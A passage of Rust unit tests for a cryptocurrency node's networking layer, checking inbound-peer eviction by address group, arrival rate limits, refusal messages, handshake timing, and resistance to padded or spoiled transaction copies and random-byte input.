        let newcomer: SocketAddr = "198.51.100.7:40000".parse().unwrap();
        assert_eq!(
            a.inbound_decision(Some(newcomer)),
            InboundDecision::Evict(inbound),
            "the most recent connection goes"
        );
        // A newcomer from a group at its share makes no room for itself.
        let same: SocketAddr = "203.0.113.200:40000".parse().unwrap();
        assert!(matches!(
            a.inbound_decision(Some(same)),
            InboundDecision::Refuse(_)
        ));
        // The most recent one brought a block we took: the next one goes.
        settle_peer(&a, inbound, at(inbound), Some(Instant::now()));
        assert_eq!(
            a.inbound_decision(Some(newcomer)),
            InboundDecision::Evict(inbound - 1)
        );
        // A newcomer within its first minute is not chosen: the next one is.
        settle_peer(&a, inbound - 1, Instant::now(), None);
        assert_eq!(
            a.inbound_decision(Some(newcomer)),
            InboundDecision::Evict(inbound - 2)
        );
        // A connection that never completed its handshake goes first, once
        // it had time to.
        a.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&9)
            .unwrap()
            .handshaked = false;
        assert_eq!(
            a.inbound_decision(Some(newcomer)),
            InboundDecision::Evict(9)
        );
        // A delivery older than ten minutes protects no more.
        a.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&9)
            .unwrap()
            .handshaked = true;
        settle_peer(&a, inbound, at(inbound), Some(at(inbound)));
        assert_eq!(
            a.inbound_decision(Some(newcomer)),
            InboundDecision::Evict(inbound)
        );
        // Everyone unprotected within its grace: the group holding four seats
        // gives one up (red-team campaign 8)...
        for id in 9..=inbound {
            settle_peer(&a, id, Instant::now(), None);
        }
        match a.inbound_decision(Some(newcomer)) {
            InboundDecision::Evict(x) => assert!((13..=16).contains(&x), "{x}"),
            other => panic!("{other:?}"),
        }
        // ...and with one seat per group, the arrival waits.
        for id in 14..=16 {
            a.disconnect(id);
            let addr: SocketAddr = format!("10.{}.0.1:21021", 100 + id).parse().unwrap();
            fake_peer(&a, 900 + id, addr, false);
            settle_peer(&a, 900 + id, Instant::now(), None);
        }
        assert!(matches!(
            a.inbound_decision(Some(newcomer)),
            InboundDecision::Refuse(_)
        ));
        a.shutdown();
    }

    /// An address group arrives a few times a minute, no more; Tor, from
    /// loopback, is not counted (red-team campaign 7).
    #[test]
    fn an_address_group_arrives_a_few_times_a_minute() {
        let a = node();
        let from =
            |k: u8| -> Option<SocketAddr> { Some(format!("10.9.{k}.1:4000").parse().unwrap()) };
        for k in 0..INBOUND_ARRIVALS_PER_GROUP as u8 {
            assert!(a.note_arrival(from(k)));
        }
        assert!(!a.note_arrival(from(200)), "the same /16 once too often");
        assert!(
            a.note_arrival(Some("10.10.0.1:4000".parse().unwrap())),
            "another group"
        );
        for _ in 0..50 {
            assert!(a.note_arrival(Some("127.0.0.1:4000".parse().unwrap())));
        }
        a.shutdown();
    }

    /// An occupant holding the oldest seats and arriving again and again
    /// evicts its own connections, not a newcomer that arrived before them,
    /// and a Tor wallet is never evicted for a connection in the clear
    /// (red-team campaign 7).
    #[test]
    fn an_occupant_arriving_again_and_again_evicts_itself() {
        let net = Network::Testnet;
        let a = Node::new(net, Chain::new(net, genesis_block(net)));
        let Some(base) = Instant::now().checked_sub(Duration::from_secs(3600)) else {
            return;
        };
        let inbound = (MAX_PEERS - RESERVED_OUTBOUND_SLOTS) as u64;
        let lo = |k: u64| -> SocketAddr { format!("127.0.0.1:{}", 40000 + k).parse().unwrap() };
        // Tor wallets settled long ago: 1 to 4. The occupant: 5 to 23, its
        // newest arrivals last. The honest newcomer: 24, older than the
        // occupant's last arrivals, past its grace.
        for id in 1..=inbound {
            let addr = if id <= 4 {
                lo(id)
            } else {
                format!("10.{id}.0.1:21021").parse().unwrap()
            };
            fake_peer(&a, id, addr, false);
        }
        for id in 1..=4 {
            settle_peer(&a, id, base + Duration::from_millis(id), None);
        }
        settle_peer(&a, inbound, base + Duration::from_secs(1000), None);
        for id in 5..inbound {
            settle_peer(&a, id, base + Duration::from_secs(2000 + id), None);
        }
        let arrival: SocketAddr = "10.200.0.1:21021".parse().unwrap();
        let out = a.inbound_decision(Some(arrival));
        assert_eq!(
            out,
            InboundDecision::Evict(inbound - 1),
            "its own newest goes"
        );
        assert!(!matches!(out, InboundDecision::Evict(id) if id <= 4 || id == inbound));
        // From one of its own groups: the newest of that group, itself.
        let again: SocketAddr = "10.20.9.9:21021".parse().unwrap();
        assert_eq!(a.inbound_decision(Some(again)), InboundDecision::Evict(20));
        // The newcomer within its first minute: an arrival from a new group
        // never takes its seat.
        settle_peer(&a, inbound, Instant::now(), None);
        for id in 5..inbound {
            settle_peer(&a, id, Instant::now(), None);
        }
        assert!(matches!(
            a.inbound_decision(Some(arrival)),
            InboundDecision::Refuse(_)
        ));
        a.shutdown();
    }

    /// Loopback, where every Tor connection arrives, holds at most half the
    /// inbound slots on a public network, and makes room only among itself.
    #[test]
    fn loopback_inbound_is_held_to_its_share() {
        let net = Network::Testnet;
        let a = Node::new(net, Chain::new(net, genesis_block(net)));
        let lo = |k: u64| -> SocketAddr { format!("127.0.0.1:{}", 40000 + k).parse().unwrap() };
        let Some(base) = Instant::now().checked_sub(Duration::from_secs(3600)) else {
            return;
        };
        let at = |k: u64| base + Duration::from_millis(k);
        let share = INBOUND_LOOPBACK_MAX as u64;
        for id in 1..=share {
            fake_peer(&a, id, lo(id), false);
            settle_peer(&a, id, at(id), None);
        }
        // A clearnet newcomer still has room.
        let clear: SocketAddr = "198.51.100.7:40000".parse().unwrap();
        assert_eq!(a.inbound_decision(Some(clear)), InboundDecision::Admit);
        // A further loopback one replaces the most recent loopback peer.
        assert_eq!(
            a.inbound_decision(Some(lo(99))),
            InboundDecision::Evict(share),
            "loopback makes room among loopback, youngest first"
        );
        // The four youngest useful and the eight oldest would protect the
        // whole pool: four seats always stay open, and a newcomer through
        // Tor is never shut out for good (red-team campaign 7, P3).
        for id in (EVICTION_PROTECT_OLDEST as u64 + 1)..=share {
            settle_peer(&a, id, at(id), Some(Instant::now()));
        }
        assert!(matches!(
            a.inbound_decision(Some(lo(99))),
            InboundDecision::Evict(_)
        ));
        a.shutdown();

        // Regtest: several nodes on one machine, no such bound.
        let r = node();
        for id in 1..=share + 4 {
            fake_peer(&r, id, lo(id), false);
        }
        assert_eq!(r.inbound_decision(Some(lo(99))), InboundDecision::Admit);
        r.shutdown();
    }

    /// A household that has filled its group's slots learns why.
    ///
    /// The real-life case: four connections from the same router address, and
    /// a fifth device rejected without a word. The log must name the real
    /// cause — the group, not a full bootstrap node —, otherwise the operator
    /// looks at the server's capacity, which has nothing to do with it.
    #[test]
    fn a_group_rejection_says_it_is_the_group() {
        let a = node();
        let household =
            |k: u16| -> SocketAddr { format!("203.0.113.45:{}", 40000 + k).parse().unwrap() };
        assert_eq!(a.inbound_rejection(Some(household(0))), None);
        for k in 0..INBOUND_PER_GROUP as u16 {
            fake_peer(&a, 300 + u64::from(k), household(k), false);
        }
        let reason = a
            .inbound_rejection(Some(household(99)))
            .expect("the household's fifth device must be rejected");
        assert!(
            reason.contains("group"),
            "the reason must name the address group: {reason}"
        );
        // Another household, on the other hand, always gets in.
        let neighbor: SocketAddr = "198.51.100.7:40000".parse().unwrap();
        assert_eq!(a.inbound_rejection(Some(neighbor)), None);
        a.shutdown();
    }

    /// The household's fifth node learns why, not only the entry point's
    /// log: the entry point sends the reason before it closes, and the node
    /// it refused records it — while the entry point gives no seat away.
    /// The same for a group that arrived too often.
    #[test]
    fn a_refused_household_node_is_told_why() {
        let entry = node();
        let household =
            |k: u16| -> SocketAddr { format!("203.0.113.45:{}", 40000 + k).parse().unwrap() };
        for k in 0..INBOUND_PER_GROUP as u16 {
            fake_peer(&entry, 300 + u64::from(k), household(k), false);
        }
        let wait = |n: &Node, addr: SocketAddr, code: &str| {
            let t = Instant::now();
            while n.refusal_from(addr) != Some(refusal_code(code).unwrap()) {
                assert!(
                    t.elapsed() < Duration::from_secs(10),
                    "the refused node was not told: {code}"
                );
                std::thread::sleep(Duration::from_millis(20));
            }
        };
        // As the listening loop does, for a connection from that household.
        let listener = TcpListener::bind("127.0.0.1:0").expect("listen");
        let at = listener.local_addr().unwrap();
        let fifth = node();
        fifth.note_entry_point(at);
        fifth.connect(at).expect("connect");
        let (s, _) = listener.accept().expect("accept");
        entry.accept_inbound(s, Some(household(99)));
        assert_eq!(entry.peer_count(), INBOUND_PER_GROUP, "a seat was given");
        wait(&fifth, at, REFUSED_GROUP_FULL);
        assert_eq!(fifth.entry_refusal(REFUSED_GROUP_FULL), Some(at));
        assert_eq!(fifth.entry_refusal(REFUSED_FULL), None);
        let t = Instant::now();
        while fifth.peer_count() > 0 {
            assert!(t.elapsed() < Duration::from_secs(10), "not closed");
            std::thread::sleep(Duration::from_millis(20));
        }
        let why = refusal_explanation(REFUSED_GROUP_FULL).unwrap();
        assert!(why.contains(&format!("at most {INBOUND_PER_GROUP} per home connection")));

        // Another household, arriving too often within the minute.
        let other =
            |k: u16| -> SocketAddr { format!("198.51.100.7:{}", 40000 + k).parse().unwrap() };
        for k in 0..INBOUND_ARRIVALS_PER_GROUP as u16 {
            assert!(entry.note_arrival(Some(other(k))));
        }
        let listener = TcpListener::bind("127.0.0.1:0").expect("listen");
        let at = listener.local_addr().unwrap();
        let caller = node();
        caller.note_entry_point(at);
        caller.connect(at).expect("connect");
        let (s, _) = listener.accept().expect("accept");
        entry.accept_inbound(s, Some(other(99)));
        assert_eq!(entry.peer_count(), INBOUND_PER_GROUP, "a seat was given");
        wait(&caller, at, REFUSED_GROUP_ARRIVALS);
        assert_eq!(caller.entry_refusal(REFUSED_GROUP_FULL), None);
        for n in [&entry, &fifth, &caller] {
            n.shutdown();
        }
    }

    /// A refused caller whose `version` came after the `reject` frame was
    /// answered with a reset, and on Windows a reset throws away what the
    /// caller had received but not read: the frame telling it why was lost
    /// (the continuous integration of 0.6.4, Windows runner). What the caller
    /// sends after its refusal is read, not answered with a reset.
    #[test]
    fn a_refused_caller_that_still_sends_is_read_not_reset() {
        use std::io::Write;
        let listener = TcpListener::bind("127.0.0.1:0").expect("listen");
        let mut caller = TcpStream::connect(listener.local_addr().unwrap()).expect("connect");
        let (s, _) = listener.accept().expect("accept");
        send_refusal(s, NETWORK_MAGIC_TESTNET, REFUSED_GROUP_ARRIVALS);
        caller
            .set_read_timeout(Some(Duration::from_secs(5)))
            .unwrap();
        let mut got = Vec::new();
        caller
            .read_to_end(&mut got)
            .expect("the frame, then the end");
        assert!(got.starts_with(&NETWORK_MAGIC_TESTNET), "{got:?}");
        let code = REFUSED_GROUP_ARRIVALS.as_bytes();
        assert!(got.windows(code.len()).any(|w| w == code), "{got:?}");
        std::thread::sleep(Duration::from_millis(100));
        caller.write_all(b"version").expect("first write");
        std::thread::sleep(Duration::from_millis(300));
        assert!(
            caller.write_all(b"verack").is_ok(),
            "the refused connection was reset"
        );
    }

    /// A refusal is read only from a node this one dialed, before its
    /// handshake, at a bootstrap address, and only for a code it knows: an
    /// inbound peer, one already handshaked, or an address learned from
    /// gossip cannot make this node say an entry point turned it away.
    #[test]
    fn a_refusal_is_read_only_from_an_entry_point_being_called() {
        let n = node();
        let addr: SocketAddr = "203.0.113.9:21121".parse().unwrap();
        n.note_entry_point(addr);
        let reject = |code: &str| Message::Reject {
            command: "version".to_string(),
            reason: code.to_string(),
        };
        fake_peer(&n, 1, addr, false);
        // Read and let go, never punished: what every node since 0.4.0
        // does with a `reject`, the version before this one included.
        assert!(n.handle(1, reject(REFUSED_GROUP_FULL)));
        assert_eq!(n.refusal_from(addr), None, "from an inbound peer");
        fake_peer(&n, 2, addr, true);
        n.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&2)
            .unwrap()
            .handshaked = true;
        assert!(n.handle(2, reject(REFUSED_GROUP_FULL)));
        assert_eq!(n.refusal_from(addr), None, "after the handshake");
        fake_peer(&n, 3, addr, true);
        assert!(n.handle(3, reject("something-else")));
        assert!(n.handle(
            3,
            Message::Reject {
                command: "tx".to_string(),
                reason: REFUSED_GROUP_FULL.to_string(),
            },
        ));
        assert_eq!(
            n.refusal_from(addr),
            None,
            "an unknown code, another command"
        );
        assert!(n.handle(3, reject(REFUSED_GROUP_FULL)));
        assert_eq!(n.refusal_from(addr), Some(REFUSED_GROUP_FULL));
        // Dialed, before its handshake, but no entry point: an address
        // learned from gossip.
        let gossip: SocketAddr = "198.51.100.20:21121".parse().unwrap();
        fake_peer(&n, 4, gossip, true);
        assert!(n.handle(4, reject(REFUSED_GROUP_FULL)));
        assert_eq!(n.refusal_from(gossip), None, "from an address of gossip");
        // Through Tor, the label of a configured bootstrap address is one.
        n.set_configured_targets(vec![gossip]);
        assert!(n.handle(4, reject(REFUSED_GROUP_FULL)));
        assert_eq!(n.refusal_from(gossip), Some(REFUSED_GROUP_FULL));
        n.shutdown();
    }

    /// A node that resolved its bootstrap list for long enough to fill the
    /// entry points still records the latest: they were kept up to the cap,
    /// and every address resolved past it was never an entry point.
    #[test]
    fn the_latest_entry_point_is_kept_once_the_list_is_full() {
        let n = node();
        let at = |k: usize| -> SocketAddr {
            format!("203.0.113.{}:{}", k % 200, 20000 + k)
                .parse()
                .unwrap()
        };
        for k in 0..MAX_ENTRY_POINTS {
            n.note_entry_point(at(k));
        }
        assert!(n.is_entry_point(at(0)));
        // Noted again when full: nothing is forgotten.
        n.note_entry_point(at(0));
        assert!(n.is_entry_point(at(MAX_ENTRY_POINTS - 1)));
        let latest = at(MAX_ENTRY_POINTS);
        n.note_entry_point(latest);
        assert!(n.is_entry_point(latest), "the latest entry point ignored");
        assert!(n.entry_points.read().unwrap().len() <= MAX_ENTRY_POINTS);
        n.shutdown();
    }

    /// Number of peers whose handshake is **complete** — the only ones
    /// `announce_block` talks to.
    ///
    /// `peer_count` also counts connections still introducing themselves. A
    /// test that waits for `peer_count() == 1` and then announces a block
    /// therefore runs a race: measured over 150 trials, in 135 cases the peer
    /// was counted before having introduced itself. The announcement then went
    /// to nobody, silently, and the test only held so far because mining the
    /// block took longer than finishing the handshake. On a loaded machine — a
    /// continuous integration runner running six hundred tests side by side —
    /// that is no longer true, and the release fails without a single line of
    /// code having changed.
    fn established_peers(n: &Node) -> usize {
        n.shared
            .lock()
            .unwrap()
            .peers
            .values()
            .filter(|p| p.handshaked)
            .count()
    }

    #[test]
    fn a_block_mined_after_connection_propagates() {
        let (a, b) = node_pair();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        b.connect(addr).expect("connection");
        // The handshake, not just the connection: see `established_peers`.
        assert!(
            wait_until(
                || established_peers(&a) == 1 && established_peers(&b) == 1,
                5
            ),
            "handshake not completed"
        );

        mine(&a, 1);
        let block = a.with_chain(|c| c.block_by_id(&c.tip_id())).unwrap();
        a.announce_block(&block);

        assert!(
            wait_until(|| b.height() == 1, 20),
            "the announced block was not fetched"
        );
        assert_eq!(b.tip_id(), a.tip_id());
        // Propagation must have gone through compact relay.
        assert!(
            b.stats.compacts_received.load(Ordering::Relaxed) > 0,
            "the block should have traveled as compact"
        );
        a.shutdown();
        b.shutdown();
    }

    #[test]
    fn a_node_refuses_to_connect_to_itself() {
        let a = node();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        a.connect(addr).expect("connection");
        // Nonce detection must end up closing both sides.
        assert!(
            wait_until(|| a.peer_count() <= 1, 10),
            "the connection to itself was not dropped"
        );
        a.shutdown();
    }

    #[test]
    fn random_bytes_do_not_bring_the_node_down() {
        let a = node();
        let addr = a.listen("127.0.0.1:0").expect("listen");

        for seed in 0..20u64 {
            if let Ok(mut s) = TcpStream::connect(addr) {
                let mut raw = vec![0u8; 256];
                let mut g = seed.wrapping_mul(2_862_933_555_777_941_757).wrapping_add(3);
                for o in raw.iter_mut() {
                    g = g.wrapping_mul(6_364_136_223_846_793_005).wrapping_add(1);
                    *o = (g >> 33) as u8;
                }
                let _ = std::io::Write::write_all(&mut s, &raw);
            }
        }

        // The node must stay alive and answer normally afterwards.
        let b = node();
        b.connect(addr).expect("connection after aggression");
        assert!(
            wait_until(|| b.peer_count() == 1, 10),
            "the node stopped answering after random bytes"
        );
        a.shutdown();
        b.shutdown();
    }

    /// A full-pool refusal is remembered across blocks, with the rate and size
    /// it was refused at, and the transaction is not requested again while the
    /// pool still has no room for it — only once it could take it.
    ///
    /// Before, the whole refusal set was emptied at every block, so each peer's
    /// re-offer of its full pool after a block made the node re-download
    /// everything it had just refused.
    #[test]
    fn a_full_pool_refusal_survives_a_block_and_waits_for_room() {
        let n = node();
        let h = Hash256([7u8; 32]);
        // A size no pool can ever hold: the pool can never take it.
        let too_big = 1usize << 40;
        {
            let mut g = n.shared.lock().unwrap();
            g.full_pool_rejected.insert(h, (1_000, too_big, 0));
            // A stale tip-scoped set: a block has moved the tip since, so this
            // would no longer block on its own.
            g.rejected_at = Hash256([9u8; 32]);
            g.rejected.insert(h);
        }
        assert!(
            !Node::should_request_tx(&n.shared.lock().unwrap(), &h),
            "a full-pool refusal is kept across the block and not fetched again \
             while there is no room"
        );
        // Once the pool could take it (a size that fits), it is worth asking
        // for again.
        n.shared
            .lock()
            .unwrap()
            .full_pool_rejected
            .insert(h, (1_000, 500, 0));
        assert!(
            Node::should_request_tx(&n.shared.lock().unwrap(), &h),
            "once the pool has room, the transaction is requested again"
        );
    }

    /// A transaction already held as an orphan, waiting for its parent, is not
    /// requested again at every offer.
    #[test]
    fn an_orphan_already_held_is_not_requested_again() {
        let n = node();
        let tx = Transaction {
            version: 1,
            inputs: vec![crate::tx::TxIn::coinbase(vec![3])],
            outputs: Vec::new(),
            lock_time: 0,
        };
        let h = tx.txid();
        assert!(
            Node::should_request_tx(&n.shared.lock().unwrap(), &h),
            "unknown and not held: worth requesting"
        );
        n.shared.lock().unwrap().orphans.add(tx, 7, Instant::now());
        assert!(
            !Node::should_request_tx(&n.shared.lock().unwrap(), &h),
            "an orphan already waiting is not fetched again"
        );
    }
}

#[cfg(test)]
mod tests_incompatible_chains {
    use super::tests_util::*;
    use super::*;
    use crate::block::BlockHeader;

    /// The defect found by running two real nodes, turned into a test.
    ///
    /// Two different geneses: the peers must notice it and part ways, instead
    /// of exchanging orphan blocks until exhaustion.
    #[test]
    fn two_nodes_with_different_geneses_part_ways() {
        let a = node_with_genesis(7);
        let b = node_with_genesis(99);
        assert_ne!(a.tip_id(), b.tip_id(), "the geneses must differ");

        mine_locally(&a, 5);
        let addr = a.listen("127.0.0.1:0").expect("listen");
        b.connect(addr).expect("connection");

        // Node b must neither progress nor keep at it.
        std::thread::sleep(Duration::from_millis(1500));
        assert_eq!(b.height(), 0, "b should not have adopted a foreign chain");
        assert!(
            b.stats.blocks_received.load(Ordering::Relaxed) < 50,
            "b downloaded {} orphan blocks: the infinite loop is back",
            b.stats.blocks_received.load(Ordering::Relaxed)
        );
        a.shutdown();
        b.shutdown();
    }

    #[test]
    fn headers_that_do_not_follow_each_other_are_rejected() {
        let a = node_with_genesis(1);
        let mut fake = BlockHeader {
            version: 1,
            prev_block: a.tip_id(),
            merkle_root: Hash256([1u8; 32]),
            uncles_root: Hash256::ZERO,
            miner: Hash256([2u8; 32]),
            time: 1,
            bits: crate::consensus::INITIAL_BITS,
            height: 1,
            nonce: 0,
        };
        let first = fake;
        // The second does not point to the first: the sequence is broken.
        fake.prev_block = Hash256([0xaa; 32]);
        fake.height = 2;

        let before = a.stats.blocks_received.load(Ordering::Relaxed);
        let _ = a.handle(999, Message::Headers(vec![first, fake]));
        assert_eq!(
            a.stats.blocks_received.load(Ordering::Relaxed),
            before,
            "no body must be requested on a broken sequence"
        );
        a.shutdown();
    }
}

#[cfg(test)]
mod tests_util {
    use super::*;
    use crate::chain::genesis_block;
    use crate::consensus::TARGET_BLOCK_SECS;
    use crate::sig::SchemeId;

    pub const NETWORK: Network = Network::Regtest;

    /// Node whose genesis is artificially distinct.
    ///
    /// The real genesis is deterministic per network — that is precisely the
    /// fix. To simulate two incompatible chains, we shift its timestamp.
    pub fn node_with_genesis(offset: u64) -> Node {
        let mut g = genesis_block(NETWORK);
        g.header.time += offset;
        g.header.nonce = 0;
        let table =
            crate::memhard::PowTable::build(crate::memhard::TableParams::for_network(NETWORK), 0);
        let _ = crate::pow::mine_with_table(&mut g.header, &table, 5_000_000);
        Node::new(NETWORK, Chain::new(NETWORK, g))
    }

    pub fn mine_locally(n: &Node, count: usize) {
        for _ in 0..count {
            let b = n.with_chain(|c| {
                let t = c.tip().time + TARGET_BLOCK_SECS;
                c.mine_block(Hash256([2u8; 32]), SchemeId::LamportOts, &[], t, 5_000_000)
            });
            if let Some(b) = b {
                n.with_chain(|c| {
                    let t = b.header.time + 1;
                    let _ = c.connect(&b, t);
                });
            }
        }
    }
}

/// Hardening 0.3.2: work outside the lock, header bucket, unrequested
/// headers.
#[cfg(test)]
mod tests_hardening {
    use super::*;
    use crate::chain::genesis_block;
    use crate::consensus::TARGET_BLOCK_SECS;
    use crate::pow::PowEngine;
    use crate::sig::SchemeId;

    const NETWORK: Network = Network::Regtest;

    fn node_pair() -> (Node, Node) {
        let g = genesis_block(NETWORK);
        (
            Node::new(NETWORK, Chain::new(NETWORK, g.clone())),
            Node::new(NETWORK, Chain::new(NETWORK, g)),
        )
    }

    /// An established peer, on a real socket whose other end nobody reads: we
    /// observe the node's state, not what it writes.
    fn established_peer(n: &Node, id: u64) -> TcpListener {
        let listener = TcpListener::bind("127.0.0.1:0").expect("listen");
        let stream = TcpStream::connect(listener.local_addr().unwrap()).expect("socket");
        let addr = stream.peer_addr().unwrap();
        let mut g = n.shared.lock().unwrap();
        g.peers.insert(
            id,
            Peer {
                addr,
                writer: Outbox::start(stream).unwrap(),
                rx: Arc::default(),
                outbound: true,
                snapshot_bucket: TokenBucket::new(Instant::now()),
                tx_bucket: TokenBucket::for_transactions(Instant::now()),
                cmpct_bucket: TokenBucket::for_compact_announcements(Instant::now()),
                user_agent: String::new(),
                channels: false,
                chan_bucket: TokenBucket::for_channel_messages(Instant::now()),
                reach_bucket: TokenBucket::for_reach_messages(Instant::now()),
                ping_bucket: TokenBucket::for_pings(Instant::now()),
                getdata_bucket: TokenBucket::for_getdata(Instant::now()),
                last_useful: None,
                last_block: None,
                deep_forks: 0,
                headers_bucket: TokenBucket::for_header_requests(Instant::now()),
                addr_bucket: TokenBucket::for_addresses(Instant::now()),
                addr_added: 0,
                onion_added: 0,
                expected_headers: 0,
                headers_asked: None,
                headers_renewed: None,
                requested_bodies: HashMap::new(),
                bodies_to_request: VecDeque::new(),
                more_expected: false,
                headers_owed: false,
                version_received: true,
                version_sent: true,
                handshaked: true,
                ban_score: 0,
                start_height: 0,
                pending: HashMap::new(),
                consecutive_orphans: 0,
                mempool_offered: false,
                version: 0,
                remote_nonce: None,
                last_received: Instant::now(),
                last_delivered: Instant::now(),
                body_overdue_rounds: 0,
                last_body_delivered: Instant::now(),
                late_bodies: VecDeque::new(),
                pending_ping: None,
                requested_txs: HashMap::new(),
                announced_waiting: VecDeque::new(),
                connected_at: Instant::now(),
            },
        );
        listener
    }

    /// A valid block mined on `n`, without connecting it.
    fn next_block(n: &Node) -> Block {
        n.with_chain(|c| {
            let t = c.tip().time + TARGET_BLOCK_SECS;
            c.mine_block(Hash256([2u8; 32]), SchemeId::LamportOts, &[], t, 5_000_000)
        })
        .expect("regtest mining")
    }

    /// Mines and connects one block on `n`; returns it.
    fn connect_block(n: &Node) -> Block {
        let b = next_block(n);
        n.with_chain(|c| c.connect(&b, b.header.time + 1))
            .expect("connect");
        b
    }

    /// A spend of `b`'s coinbase whose key and signature have the sizes the
    /// scheme fixes (their content does not matter: a rate refusal comes before
    /// any signature), paying `fee`.
    fn canonical_spend(b: &Block, fee: u64) -> Transaction {
        let cb = &b.transactions[0];
        let s = SchemeId::LamportOts;
        Transaction {
            version: 1,
            inputs: vec![crate::tx::TxIn {
                prev_out: crate::tx::OutPoint {
                    txid: cb.txid(),
                    index: 0,
                },
                witness: crate::tx::Witness {
                    pubkey: vec![1u8; s.pubkey_len()],
                    signature: vec![2u8; s.sig_len()],
                },
                sequence: 0,
            }],
            outputs: vec![crate::tx::TxOut {
                value: crate::amount::Amount::from_units(cb.outputs[0].value.units() - fee),
                scheme: s,
                pubkey_hash: Hash256([5u8; 32]),
            }],
            lock_time: 0,
        }
    }

    /// The same transaction, its signature padded: same `txid`, heavier.
    fn padded(tx: &Transaction, extra: usize) -> Transaction {
        let mut p = tx.clone();
        p.inputs[0].witness.signature.extend(vec![0u8; extra]);
        assert_eq!(p.txid(), tx.txid());
        p
    }

    /// Finding 9: a copy of a transaction padded to a lower rate, refused by a
    /// full pool, must not get the honest copy ignored. The `txid` leaves the
    /// witness out, so the refusal was remembered for every copy, and the
    /// honest one was never requested again while the pool stayed full.
    #[test]
    fn a_padded_copy_refused_by_a_full_pool_does_not_shut_out_the_honest_one() {
        let (_a, b) = node_pair();
        let _p = established_peer(&b, 7);
        let block = connect_block(&b);
        let honest = canonical_spend(&block, block.transactions[0].outputs[0].value.units() / 2);
        let bloated = padded(&honest, 50_000);
        let txid = honest.txid();

        // A pool with no room at all: refused before any signature.
        b.shared.lock().unwrap().mempool = Mempool::with_capacity(1);
        let _ = b.handle(7, Message::Tx(Box::new(bloated)));

        // Now room for the honest copy, not for the padded one.
        b.shared.lock().unwrap().mempool = Mempool::with_capacity(honest.encode().len() + 100);
        assert!(
            Node::should_request_tx(&b.shared.lock().unwrap(), &txid),
            "a padded copy's refusal shut the honest transaction out"
        );
    }

    /// The same for a fee-floor refusal: a copy padded below the minimum rate
    /// must not keep the honest one away until the next block.
    #[test]
    fn a_padded_copy_under_the_fee_floor_does_not_shut_out_the_honest_one() {
        let (_a, b) = node_pair();
        let _p = established_peer(&b, 7);
        let block = connect_block(&b);
        // Just above the floor as it is; far below it once padded.
        let probe = canonical_spend(&block, 0);
        let weight = probe.weight(crate::consensus::WITNESS_DISCOUNT);
        let fee = crate::mempool::MIN_FEE_RATE * weight / 1000 + 10;
        let honest = canonical_spend(&block, fee);
        let bloated = padded(&honest, 200_000);
        let _ = b.handle(7, Message::Tx(Box::new(bloated)));
        assert!(
            Node::should_request_tx(&b.shared.lock().unwrap(), &honest.txid()),
            "a padded copy's fee refusal shut the honest transaction out"
        );
    }

    /// The same for a penalty by `Forfeit` that would take the place of
    /// another: a copy of it with a spoiled witness, sent first, is refused as
    /// a double spend, and must not get the good one ignored until the next
    /// block. Anyone can make such a copy, for nothing. A refusal that holds
    /// for every copy, for want of a higher fee, is still remembered.
    #[test]
    fn a_spoiled_copy_of_a_better_penalty_does_not_shut_out_the_good_one() {
        use crate::forfeit::testing::{output, penalty};
        let (_a, b) = node_pair();
        let _p = established_peer(&b, 7);
        connect_block(&b);
        let (op, entry) = output(9);
        b.with_chain(|c| c.utxo.insert(op, entry));
        let (held, good) = (penalty(op, 100), penalty(op, 5_000));
        let mut spoiled = good.clone();
        spoiled.inputs[0].witness.signature[7] ^= 1;
        assert_eq!(spoiled.txid(), good.txid());

        let _ = b.handle(7, Message::Tx(Box::new(held.clone())));
        assert!(b.shared.lock().unwrap().mempool.contains(&held.txid()));
        let _ = b.handle(7, Message::Tx(Box::new(spoiled)));
        assert!(
            Node::should_request_tx(&b.shared.lock().unwrap(), &good.txid()),
            "a spoiled copy shut the good penalty out"
        );
        let _ = b.handle(7, Message::Tx(Box::new(good.clone())));
        {
            let g = b.shared.lock().unwrap();
            assert!(g.mempool.contains(&good.txid()) && !g.mempool.contains(&held.txid()));
        }
        let poor = penalty(op, 5_999);
        let _ = b.handle(7, Message::Tx(Box::new(poor.clone())));
        assert!(!Node::should_request_tx(
            &b.shared.lock().unwrap(),
            &poor.txid()
        ));
    }

    /// Pushed at us unasked, an early `Forfeit` is excused for two days before
    /// the height, not before: from the release on it would cost its sender
    /// nothing, and neither is it remembered. What we asked for is excused at
    /// any distance: `tests/forfeit_far_below.rs`.
    #[test]
    fn an_early_forfeit_pushed_at_us_is_excused_for_the_last_two_days_only() {
        let notice = crate::consensus::POLICY_ACTIVATION_NOTICE;
        for h in [10_000, 15_050] {
            assert!(!a_little_before(h - notice - 1, h));
            assert!(a_little_before(h - notice, h));
            assert!(a_little_before(h - 1, h));
            assert!(!a_little_before(h, h), "the rule is there");
            assert!(!a_little_before(h + 1, h));
        }
        assert!(a_little_before(1, 10), "a height closer than the notice");
        for next in [0, 1, 20_000, u64::MAX - 1, u64::MAX] {
            assert!(!a_little_before(next, u64::MAX), "no height at all");
        }
    }

    /// The node's own penalty, raised by a stranger, is still its own, on disk
    /// too: after a crash it is the better one that comes back. Written once
    /// the lock is let go, as every payment of the wallet.
    #[test]
    fn a_penalty_a_stranger_raised_is_written_with_the_node_s_own() {
        use crate::forfeit::testing::{output, penalty};
        let b = Arc::new(node_pair().1);
        let _p = established_peer(&b, 7);
        connect_block(&b);
        let (op, entry) = output(9);
        b.with_chain(|c| c.utxo.insert(op, entry));
        type Written = Arc<Mutex<Vec<(Vec<Transaction>, bool)>>>;
        let written: Written = Arc::default();
        let (to, node) = (written.clone(), Arc::downgrade(&b));
        b.with_mempool(|m| {
            m.set_local_sink(Box::new(move |_, new| {
                let free = node.upgrade().is_some_and(|n| n.shared.try_lock().is_ok());
                to.lock().unwrap().push((new, free));
                false
            }))
        });
        let (own, raised) = (penalty(op, 100), penalty(op, 5_000));
        let raised_id = raised.txid();
        b.with_chain_and_mempool(|c, m| m.accept_local(&own, &c.utxo, NETWORK, c.height()))
            .unwrap();
        let _ = b.handle(7, Message::Tx(Box::new(raised.clone())));
        assert!(b.shared.lock().unwrap().mempool.contains(&raised.txid()));
        let written = std::mem::take(&mut *written.lock().unwrap());
        assert_eq!(
            written,
            vec![(vec![own.clone()], true), (vec![raised.clone()], true)]
        );
        // What a crash leaves on disk, read back in that order.
        b.with_chain_and_mempool(|c, m| {
            let mut back = Mempool::new();
            let saved = [own, raised.clone()];
